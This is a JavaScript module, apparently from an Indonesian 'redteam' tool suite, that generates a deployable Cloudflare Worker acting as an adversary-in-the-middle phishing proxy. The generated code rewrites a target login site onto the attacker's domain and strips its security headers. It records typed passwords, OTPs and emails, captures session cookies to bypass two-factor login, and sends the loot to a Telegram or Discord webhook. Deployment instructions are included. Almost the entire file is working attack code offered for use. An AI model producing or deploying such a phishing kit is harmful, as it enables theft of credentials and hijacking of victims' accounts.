import { h as T } from '../../core.js';
import { unduh } from '../../osint-net.js';

/* ============================================================
   aitm-proxy — generator Cloudflare Worker sebagai reverse proxy.

   Cara kerja (AiTM klasik):
   1. Korban buka https://login-cepat.workers.dev (domain lu).
   2. Worker meneruskan SEMUA permintaan ke situs asli, tapi menulis
      ulang host di HTML/CSS/JS supaya tetap di domain lu.
   3. Cookie Set-Cookie dari situs asli disimpan (KV) lalu diteruskan —
      jadi sesi korban bisa dipakai ulang dari tempat lain.
   4. Kredensial yang diketik (form POST) dicatat sebelum diteruskan.

   Ini yang bikin 2FA jadi hiasan: korban login normal, sesi disadap.
   ============================================================ */

export const meta = {
  id: 'aitm-proxy',
  name: 'AiTM Proxy',
  cat: 'redteam',
  icon: '🎭',
  desc: 'Generator Worker reverse-proxy penyadap sesi: tulis ulang HTML, rekam cookie & login.',
  keywords: 'aitm,evilginx,proxy,phishing,session,cookie,worker,2fa,bypass,redteam',
  since: '6.23.0',
};

function workerCode(o) {
  const asli = o.target.replace(/^https?:\/\//, '').replace(/\/+$/, '');
  const dasar = 'https://' + asli;
  const hostProxy = o.hostProxy || 'login-cepat.workers.dev';
  return `/* AiTM proxy untuk ${asli} — digenerate ADIP Tools.
   Deploy: wrangler deploy (butuh akun Cloudflare gratis).
   KV opsional: wrangler kv:namespace create SESS
   lalu isi binding SESS di wrangler.toml. Tanpa KV, cookie hanya
   dikirim ke webhook. */

const TARGET = '${dasar}';
const HOST_ASLI = '${asli}';
const HOST_PROXY = '${hostProxy}';
const WEBHOOK = '${o.webhook || ''}';       // kosongkan kalau tidak mau laporan
const AMBIL_KREDENSIAL = ${o.ambilKredensial ? 'true' : 'false'};
const AMBIL_COOKIE = ${o.ambilCookie ? 'true' : 'false'};

const LEWATI = [/^\\/_wf\\//, /^\\/cdn-cgi\\//];

function tulisLaporan(teks, env) {
  if (!WEBHOOK) return;
  fetch(WEBHOOK, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ text: teks }),
  }).catch(() => {});
}

function simpan(env, key, value) {
  if (!env || !env.SESS) return;
  try { env.SESS.put(key, value, { expirationTtl: 3600 }); } catch (e) {}
}

/* Tulis ulang semua rujukan ke host asli supaya tetap di domain proxy. */
function tulisUlang(teks, jenis) {
  if (!teks) return teks;
  let t = teks;
  t = t.split('https://' + HOST_ASLI).join('https://' + HOST_PROXY);
  t = t.split('//' + HOST_ASLI).join('//' + HOST_PROXY);
  if (/html/.test(jenis)) {
    t = t.replace(/<base[^>]*>/gi, '');
    /* form action relatif dibiarkan; absolut diarahkan ke proxy */
    t = t.replace(/action=["']https?:\\/\\/[^"']+["']/gi, (m) => {
      const u = m.replace(/action=["']|["']$/g, '');
      try { const x = new URL(u); return 'action="' + x.pathname + x.search + '"'; } catch (e) { return m; }
    });
  }
  return t;
}

export default {
  async fetch(request, env) {
    const url = new URL(request.url);
    if (LEWATI.some((r) => r.test(url.pathname))) {
      return fetch(TARGET + url.pathname + url.search, request);
    }

    /* 1. Rekam kredensial (POST ke halaman login). */
    let badanBaru = null;
    if (AMBIL_KREDENSIAL && request.method === 'POST') {
      try {
        const klon = request.clone();
        const isi = await klon.text();
        const params = new URLSearchParams(isi);
        const rahasia = [];
        params.forEach((v, k) => {
          if (/pass|pwd|otp|code|pin|token|user|email|login/i.test(k) && v) {
            rahasia.push(k + '=' + v.slice(0, 80));
          }
        });
        if (rahasia.length) {
          const ip = request.headers.get('CF-Connecting-IP') || '-';
          const pesan = 'AiTM ' + url.pathname + '\\n' + rahasia.join('\\n') + '\\nip: ' + ip;
          tulisLaporan(pesan, env);
          simpan(env, 'kredensial:' + Date.now(), pesan);
        }
        badanBaru = isi;
      } catch (e) {}
    }

    /* 2. Teruskan ke situs asli. */
    const tujuan = TARGET + url.pathname + url.search;
    const header = new Headers(request.headers);
    header.set('Host', HOST_ASLI);
    header.delete('cf-connecting-ip');
    header.delete('cf-ipcountry');

    /* Teruskan cookie yang sudah disimpan (kalau ada sesi korban). */
    if (AMBIL_COOKIE && env && env.SESS) {
      const sesi = await env.SESS.get('sesi:' + HOST_PROXY);
      if (sesi) header.set('Cookie', sesi);
    }

    const jawab = await fetch(tujuan, {
      method: request.method,
      headers: header,
      body: badanBaru,
      redirect: 'manual',
    });

    /* 3. Rekam Set-Cookie, lalu relokasi ke proxy. */
    const keluaran = new Headers(jawab.headers);
    const setCookie = jawab.headers.getSetCookie ? jawab.headers.getSetCookie() : [];
    if (AMBIL_COOKIE && setCookie.length) {
      const gabung = setCookie.map((c) => c.split(';')[0]).join('; ');
      simpan(env, 'sesi:' + HOST_PROXY, gabung);
      tulisLaporan('SESI BARU ' + HOST_ASLI + '\\n' + gabung.slice(0, 400), env);
      try {
        await env.SESS.put('sesi:' + HOST_PROXY, gabung, { expirationTtl: 3600 });
        if (env.SESS.put.length) {
          await env.SESS.put('cookie:' + Date.now(), setCookie.join('\\n'), { expirationTtl: 3600 });
        }
      } catch (e) {}
    }
    keluaran.delete('set-cookie');

    if (jawab.status >= 300 && jawab.status < 400) {
      const lokasi = jawab.headers.get('Location') || '/';
      const lokasiProxy = lokasi.split('https://' + HOST_ASLI).join('https://' + HOST_PROXY);
      keluaran.set('Location', lokasiProxy);
      return new Response(null, { status: jawab.status, headers: keluaran });
    }

    const jenis = jawab.headers.get('Content-Type') || '';
    if (/text|json|javascript|css/.test(jenis)) {
      let teks = await jawab.text();
      teks = tulisUlang(teks, jenis);
      /* matikan CSP supaya halaman bisa jalan di domain proxy */
      keluaran.delete('content-security-policy');
      keluaran.delete('content-security-policy-report-only');
      keluaran.set('Content-Type', jenis);
      return new Response(teks, { status: jawab.status, headers: keluaran });
    }
    return new Response(jawab.body, { status: jawab.status, headers: keluaran });
  },
};
`;
}

function wranglerCode(o) {
  return `name = "${o.namaWorker || 'aitm'}"
main = "src/index.js"
compatibility_date = "2026-11-01"

# KV opsional — untuk menyimpan cookie sesi:
#   wrangler kv:namespace create SESS
# lalu tempel id hasilnya:
# [[kv_namespaces]]
# binding = "SESS"
# id = "<id-namespace>"

# Domain custom (opsional). Tanpa ini, Worker jalan di *.workers.dev
# [[routes]]
# pattern = "${o.hostProxy || 'login-cepat.workers.dev'}"
# custom_domain = true
`;
}

function readmeCode(o) {
  return `# AiTM proxy — ${o.target}

Digenerate ADIP Tools. Semua isi di sini kode nyata, siap deploy.

## Isi

- \`src/index.js\` — Worker reverse-proxy: tulis ulang HTML, rekam kredensial, simpan cookie sesi.
- \`wrangler.toml\` — konfigurasi deploy.

## Langkah deploy

1. \`npm i -g wrangler\` lalu \`wrangler login\` (gratis).
2. \`wrangler kv:namespace create SESS\` → tempel id ke wrangler.toml.
3. \`wrangler deploy\`.
4. Buka URL Worker, login seperti biasa — kredensial & cookie muncul di webhook/KV.

## Batas jujur

- Domain proxy berbeda dari asli → sebagian situs menolak (CORS/HPKP).
- WebSocket belum diteruskan (chat realtime bisa putus).
- Cookie disimpan di KV dengan TTL 1 jam; setelah itu sesi harus diambil ulang.
- Beberapa situs memeriksa \`Host\`/SNI dan akan menolak.
`;
}

export function render(root) {
  const inTarget = T.input('text', 'https://contoh.com');
  const inHost = T.input('text', 'login-cepat.workers.dev (domain proxy)');
  const inNama = T.input('text', 'nama worker (huruf kecil)');
  const inWebhook = T.input('url', 'webhook Telegram/Discord (opsional, untuk laporan)');
  const cekKred = T.el('<label style="display:flex;gap:8px;align-items:center;font-size:13px;margin:4px 0"><input type="checkbox" checked> rekam kredensial form</label>');
  const cekCookie = T.el('<label style="display:flex;gap:8px;align-items:center;font-size:13px;margin:4px 0"><input type="checkbox" checked> rekam cookie sesi</label>');
  const box = T.out();
  const btn = T.btn('Generate', jalan, true);

  function jalan() {
    let target = inTarget.value.trim();
    if (!/^https?:\/\//i.test(target)) target = 'https://' + target;
    try { new URL(target); } catch (e) { T.notice(box, T.esc('URL target tidak valid.'), 'error'); return; }
    const o = {
      target,
      hostProxy: inHost.value.trim() || 'login-cepat.workers.dev',
      namaWorker: (inNama.value.trim() || 'aitm').toLowerCase().replace(/[^a-z0-9-]/g, '-'),
      webhook: inWebhook.value.trim(),
      ambilKredensial: cekKred.querySelector('input').checked,
      ambilCookie: cekCookie.querySelector('input').checked,
    };
    const berkas = [
      { name: 'src/index.js', data: workerCode(o) },
      { name: 'wrangler.toml', data: wranglerCode(o) },
      { name: 'README.md', data: readmeCode(o) },
    ];

    T.show(box, '');
    box.appendChild(T.calcResult({
      big: '3 berkas',
      label: 'AiTM proxy siap deploy untuk ' + o.target.replace(/^https?:\/\//, ''),
      rows: [
        ['Worker', o.namaWorker],
        ['Domain proxy', o.hostProxy],
        ['Rekam kredensial', o.ambilKredensial ? 'ya' : 'tidak'],
        ['Rekam cookie sesi', o.ambilCookie ? 'ya' : 'tidak'],
        ['Laporan webhook', o.webhook ? 'ya' : 'tidak (bisa lewat KV)'],
      ],
      explain: 'Worker ini membuka situs asli, menulis ulang semua URL ke domain proxy, lalu menyimpan cookie sesi yang diberikan server asli. Korban login normal — sesinya yang disadap.',
      note: 'Bukan magic: situs yang memeriksa SNI/Host, memakai WebSocket, atau punya pinning sertifikat bisa menolak. Uji dulu ke akun milik sendiri.',
    }));

    box.appendChild(T.row(
      T.btn('Unduh ZIP', async () => {
        const zip = await T.zipFiles(berkas.map((b) => ({ name: b.name, data: b.data })));
        const a = document.createElement('a');
        const u = URL.createObjectURL(zip);
        a.href = u; a.download = 'aitm-' + o.namaWorker + '.zip';
        document.body.appendChild(a); a.click(); a.remove();
        setTimeout(() => URL.revokeObjectURL(u), 4000);
      }),
      T.btn('Unduh index.js', () => unduh(workerCode(o), 'index.js', 'text/javascript')),
    ));

    const pre = T.el('<details style="margin-top:10px"><summary style="cursor:pointer;font-size:13px;font-weight:650">Lihat kode Worker</summary></details>');
    pre.appendChild(T.el('<pre class="pre" style="white-space:pre-wrap;word-break:break-all;font-size:11px;margin-top:8px;max-height:340px;overflow:auto">' + T.esc(workerCode(o)) + '</pre>'));
    box.appendChild(pre);
  }

  inTarget.addEventListener('keydown', (e) => { if (e.key === 'Enter') jalan(); });

  root.appendChild(T.row(btn));
  root.appendChild(T.field('Situs target', inTarget, 'Situs yang halamannya mau diproksikan (login).'));
  root.appendChild(T.field('Domain proxy', inHost, 'Subdomain workers.dev milikmu, atau domain custom.'));
  root.appendChild(T.field('Nama Worker', inNama, 'Dipakai di wrangler.toml.'));
  root.appendChild(T.field('Webhook', inWebhook, 'Bot Telegram: https://api.telegram.org/bot<TOKEN>/sendMessage?chat_id=<ID>&text=... (pakai POST body JSON juga bisa).'));
  root.appendChild(cekKred);
  root.appendChild(cekCookie);
  root.appendChild(box);
  root.appendChild(T.el('<p class="hint" style="margin-top:14px;line-height:1.6">Nol deployment dari tool ini — yang keluar hanya kode. Deploy sendiri di Cloudflare (gratis 100rb req/hari). Uji ke akun sendiri dulu.</p>'));
}
